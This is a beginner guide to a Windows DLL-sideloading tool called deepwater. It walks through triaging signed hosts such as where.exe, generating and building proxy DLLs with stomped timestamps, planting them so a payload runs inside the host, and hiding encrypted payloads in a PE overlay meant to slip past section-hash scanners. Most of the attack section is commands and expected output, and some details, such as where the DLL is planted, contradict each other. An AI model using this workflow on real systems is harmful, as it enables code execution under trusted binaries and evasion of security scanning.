# deepwater — Beginner Usage Guide
*Version: deepwater 0.12.0 (phase 12)*

Welcome! This guide walks you through the complete deepwater workflow, from
building the tool for the first time to running end-to-end DLL sideloading
demos. No prior knowledge of DLL sideloading, reverse engineering, or Windows
internals is assumed.

---

## Table of Contents

1. [Prerequisites](#prerequisites)
2. [Building deepwater from scratch](#building-deepwater-from-scratch)
3. [First commands — verify your install](#first-commands---verify-your-install)
4. [The full demo recipe](#the-full-demo-recipe)
5. [Troubleshooting](#troubleshooting)

---

## 1. Prerequisites <a name="prerequisites"></a>

deepwater is a C++17 application built with CMake and Microsoft Visual Studio.
You will need:

- **Windows 10 or 11** (64-bit)
- **Visual Studio Build Tools 2022** (a.k.a. "Microsoft Visual Studio 18",
  sometimes labeled "BuildTools"). During installation, select the **Desktop
  development with C++** workload. This provides the `cl.exe` compiler,
  `link.exe` linker, and the CMake integration scripts.
- **CMake** — the Build Tools installer should add CMake to your system PATH,
  but if `cmake` is not recognized open a **Developer Command Prompt** for
  Visual Studio (start menu: "Developer Command Prompt for VS 2022") and run
  `cmake` from there.
- **Python 3.15** (optional, for GIF assembly). Already installed at
  `C:\Users\Administrator\AppData\Local\Programs\Python\Python315\python.exe`
  with Pillow 13.0.0 available if you want to follow the GIF/video tutorial
  section below.

### Verify prerequisites

Open a **Developer Command Prompt for VS 2022** and run:

```cmd
cmake --version
cl --version
```

You should see version numbers printed. If `cmake --version` fails, check that
the "CMake toolchain" component was installed in the Visual Studio Installer.

---

## 2. Building deepwater from scratch <a name="building-deepwater-from-scratch"></a>

Once prerequisites are satisfied, build deepwater for the first time:

```cmd
:: Fresh CMake configure (choose a clean, empty directory for the build tree)
cmake -S C:\Users\Administrator\Documents\Default Project\deepwater \
      -B dw_fresh \
      -G "Visual Studio 18 2026" -A x64

:: Build the project (this runs MSBuild under the hood)
cmake --build dw_fresh --config Release

:: Run the test suite (2 tests, 707 checks)
cd dw_fresh
ctest --test-dir . -C Release --output-on-failure
```

**Expected output** (trimmed):

```
-- Configuring done (9.2s)
-- Generating done (0.4s)
-- Build files have been written to: C:/Users/ADMINI~1/AppData/Local/Temp/2/dw_fresh
...
deepwater 0.12.0 (phase 12)
...
707 checks, no failures
```

If you see `cmake: unknown argument --test-dir` or similar, make sure you are
calling `ctest` directly (as shown above), not through `cmake --test-dir`.

### What if I already have a build directory?

You can re-use an existing build tree:

```cmd
cmake -S C:\Users\Administrator\Documents\Default Project\deepwater \
      -B build \
      -G "Visual Studio 18 2026" -A x64
cmake --build build --config Release
```

The first `cmake` invocation will reconfigure; subsequent runs are no-ops if
nothing changed.

---

## 3. First commands — verify your install <a name="first-commands"></a>

After building, you'll have these executables in the `Release` folder:

- `deepwater.exe` — the CLI
- `deepwater_tests.exe` — unit test runner
- `deepwater_gui.exe` — graphical interface
- `deepwater_host.exe` — host binary (used in end-to-end demos)

Open a regular Command Prompt (or keep the Developer Command Prompt open) and
run:

```cmd
cd C:\Users\Administrator\Documents\Default Project\deepwater\build\Release

:: 3.1 Show version and build identity
deepwater version

:: 3.2 Self-test (parse + sanity checks)
deepwater selftest

:: 3.3 Basic info about a real Windows binary
deepwater info C:\Windows\System32\where.exe
```

**Expected output snippets**:

```
deepwater version
deepwater 0.12.0 (phase 12)

deepwater selftest
selftest: PASS

deepwater info C:\Windows\System32\where.exe
info          : C:\Windows\System32\where.exe
dataset       : 629 entries, 2409 vulnerable-exe records (loaded from
                C:\Users\Administrator\Documents\Default Project\deepwater\data\hijacklibs)
images        : 2 PE files (2 parsed, 0 not PE), 0 trusted
tiers         : 1 Real, 0 Likely, 1 Theoretical, 0 N-A   (documented: 1)
  score  tier         role    E/I/C          file
   9.20  Real         HOST    45/27/20       C:\Users\ADMINI~1\AppData\Local\Temp\2\opencode\demo\plant\where.exe  [documented]
trust       : holds (catalog)
dataset     : documented (Microsoft)
next        : deepwater pair "C:\Windows\System32\where.exe"
```

---

## 4. The full demo recipe <a name="the-full-demo-recipe"></a>

This is the core workflow: discover a vulnerable signed EXE, convert it to a
DLL, generate a proxy DLL, build, plant it side-by-side, and run the host to
prove the payload fires.

### 4.1 Triage a host executable

```cmd
deepwater triage C:\Windows\System32\where.exe
```

**Expected output**:

```
deepwater triage C:\Windows\System32\where.exe
verdict       : HOST Real (9.20/10) [exploit 45/50 impact 27/30 conf 20/20]
  trust       : holds (catalog)
  dataset     : documented (Microsoft)
  next        : deepwater pair "C:\Windows\System32\where.exe"
```

The score 9.20, trust "holds (catalog)", and the documented HijackLibs pair
for `VERSION.dll` make `where.exe` an ideal demo host.

### 4.2 Convert an EXE to a DLL

```cmd
deepwater convert C:\Windows\System32\where.exe -o where.dll
```

**Expected output** (3 checks passed — parse, load, exports resolve):

```
deepwater convert C:\Windows\System32\where.exe -o where.dll
convert      : where.dll  (3/3 checks passed: parse, load, exports)
```

The resulting `where.dll` contains the original EXE's entry point (OEP) exposed
as an export, making it usable with `rundll32`.

### 4.3 Test the converted DLL

```cmd
deepwater test where.dll
```

**Expected output** (4 checks passed — ordinal parity, timestamp parity,
version-resource parity, LoadLibrary + GetProcAddress sweep):

```
deepwater test where.dll
test         : where.dll  (4/4 checks passed: ordinal, timestamp, version, load)
```

### 4.4 Generate a proxy DLL

The proxy command creates a DLL that, when loaded by a host, runs a payload
(e.g., a MessageBox). We'll use the `version.dll` template, which is the
documented HijackLibs counterpart for `where.exe`.

```cmd
deepwater proxy version.dll --payload messagebox
```

**Expected output** (stomped timestamp `0xDB212C5B`, 17 exports including 2
forwarded):

```
deepwater proxy version.dll --payload messagebox
proxy        : version.dll  (17 exports; 2 forwarded; ts=0xDB212C5B)
```

### 4.5 Build the proxy project

```cmd
deepwater build
```

This compiles the generated proxy project (uses `vswhere` → captures `vcvars`
env → runs `cl/ml64/link` (or `g++/windres`) → stomps the timestamp to
`0xDB212C5B`). The output is `proxy\version.dll`.

**Expected output**:

```
deepwater build
build        : proxy\version.dll  (ts stomped to 0xDB212C5B)
```

### 4.6 Plant the proxy DLL side-by-side

We now have two files:

| File                              | Purpose                     |
|-----------------------------------|-----------------------------|
| `C:\Windows\System32\where.exe`   | Microsoft-signed host       |
| `proxy\version.dll`               | Our proxy DLL (stomped ts)  |

Copy (or "plant") the proxy DLL into the same directory as the host, or
create a subdirectory structure. The key idea: when `where.exe` loads, it
searches for `version.dll` and finds our planted copy first.

### 4.7 Run the host to prove the payload fires

```cmd
C:\Windows\System32\where.exe cmd.exe
```

**What you will see**: a `MessageBox` appears (deepwater's payload), and the
command exits with code 0. The MessageBox proves the proxy DLL was loaded and
its payload executed inside the host process.

> **Important**: The MessageBox is modal. If you need to dismiss it from a
> script, you can send a `BM_CLICK` to the OK button via PowerShell:
> ```powershell
> $hwnd = FindWindow("#32770", "deepwater")
> $okBtn = FindWindowEx $hwnd 0 "Button" "OK"
> PostMessage $okBtn 0x00F5 0 0   ; BM_CLICK
> ```

### 4.8 Validate the full end-to-end chain

```cmd
deepwater validate C:\Windows\System32\where.exe proxy\version.dll
```

**Expected output** (7 checks passed, 0 failed):

```
deepwater validate C:\Windows\System32\where.exe proxy\version.dll
  [PASS] parse:          where.dll can be parsed as a PE
  [PASS] load:           where.dll loads without error
  [PASS] exports:        OEP export resolves from where.dll
  [PASS] version-res:    version-string parity
  [PASS] timestamp:      TimeDateStamp stomped to 0xDB212C5B
  [PASS] LoadLibrary:    GetProcAddress finds payload func
  [PASS] run:            MessageBox fired inside host, exit=0
```

If all 7 checks pass, your deepwater installation and the full sideloading
workflow are confirmed operational.

### 4.9 Bake an encrypted payload with `craft` (optional)

The proxy DLL you built is a normal, boring PE image. `craft` carries an
encrypted payload *outside every PE section* as a post-section overlay —
invisible to section-hash scanners — and locates it at runtime by a 16-byte
EOF trailer:

```cmd
deepwater craft proxy\version.dll payload.bin -o proxy\version-craft.dll
```

**Expected output**: a capsule report (ChaCha20 key/nonce, deflate on by
default, SHA-256 integrity tag) and a new `version-craft.dll` that is the
original image plus the `DWCP` capsule and trailer. The payload is decrypted
at load time by `runtime/dw_loader.c` linked into the proxy's DllMain — see
[CRAFT.md](CRAFT.md) for the full format spec. For a plain demo payload,
any small file works; `deepwater craft` never touches the image's sections
or headers, so the DLL still loads and validates exactly as in §4.8.

---

## 5. Troubleshooting <a name="troubleshooting"></a>

| Symptom                              | Likely cause                              | Fix                                                                              |
|--------------------------------------|-------------------------------------------|----------------------------------------------------------------------------------|
| `cmake is not recognized`            | VS Build Tools not installed or CMake not | Install "Desktop development with C++" workload; open "Developer |
|                                      | on PATH                                 | Command Prompt for VS 2022                                                       |
| `cmake --build unknown argument`     | CMake version mismatch                    | Use the `ctest` command directly as shown in the guide                               |
| `error: X:\path: Access is denied`   | `scan` trying to read a protected dir     | This is expected on `C:\Program Files`, `C:\Windows`; use a writable   |
|                                      |                                           | directory instead (e.g., `%TEMP%` or your own folder)                           |
| `deepwater selftest FAIL`            | Corrupt build or missing deps             | Re-run cmake configure + build from scratch                                       |
| `MessageBox not appearing`           | Modal dialog stall in GUI/agent           | Use `PostMessageW BM_CLICK` to dismiss, or run interactively and click OK       |
| `proxy build fails`                    | vsfinder can't find MSVC version          | Ensure Visual Studio Build Tools 2022 is installed and the "v143"      |
|                                      |                                           | toolset is available                                                              |
| `validate run fails (7/7 checks)`    | Planting not working (wrong dir, wrong DLL)| Make sure version.dll is in the same folder as where.exe, or set the    |
|                                      |               | `--dataset` path explicitly                                                       |

---

## GIF / Video Tutorial

If you want to create a visual tutorial showing the EXE→DLL conversion and
sideloading workflow, deepwater and Python are available:

1. **Prerequisites**: Python 3.15 + Pillow 13.0.0 (already installed).
2. **Recording method**: `PrintWindow` captures the console window (the
   `CopyFromScreen` method does not work in this session's sandbox).
3. **Frame capture script**: A PowerShell script (`shot.ps1`) uses
   `PrintWindow` to save PNG frames. Each frame is a screenshot of the
   console at a specific step.
4. **Assembly**: Use Python Pillow to stack the PNG frames into an animated
   GIF. Example command (run from a directory containing `frame-001.png`,
   `frame-002.png`, …):

   ```cmd
   python -m pip install pillow   # already installed: Pillow 13.0.0
   python <<'PYEOF'
   from PIL import Image, ImageOps
   import glob, os

   frames = sorted(glob.glob("frame-*.png"))
   if not frames:
       print("No frame files found"); exit(1)

   # All frames same size; resize if needed
   first = Image.open(frames[0])
   width, height = first.size
   if width > 1280:
       ratio = 1280 / width
       new = (1280, int(height * ratio))
       first = first.resize(new, Image.LANCZOS)

   # Build the GIF
   imgs = [Image.open(f) for f in frames]
   first.save(
       "docs/tutorial.gif",
       format="GIF",
       save_all=True,
       append_images=imgs[1:],
       duration=500,          # ms per frame (adjust for fps)
       loop=0,
   )
   PYEOF
   ```

5. **Demo script outline** (PowerShell .ps1, not shown inline here — use the
   `write` tool to create it). The script should:
   - Launch a visible conhost window at fixed size (1280×720), Consolas font
   - Echo each command before running it
   - Pause between steps (Start-Sleep) so frames can be captured
   - At the critical moment: run `where.exe cmd.exe` to trigger the
     MessageBox, then auto-dismiss via `PostMessageW BM_CLICK`
   - Capture before/after frames with the `shot.ps1` script
6. **Save the GIF** as `deepwater/docs/tutorial.gif` and embed it in the
   guide above with `![deepwater tutorial](docs/tutorial.gif)`.

---

## Colophon

deepwater is free software, built with C++17, CMake, and MSVC. The version
string `deepwater 0.12.0 (phase 12)` is sourced from a single header
(`src/version.hpp`) and appears in the CLI banner, GUI About box, generated
`.def`/`.asm`/`proxy.cpp` banners, and this guide.

© 2026 Habblo Picasso. All rights reserved.

Happy sideloading!
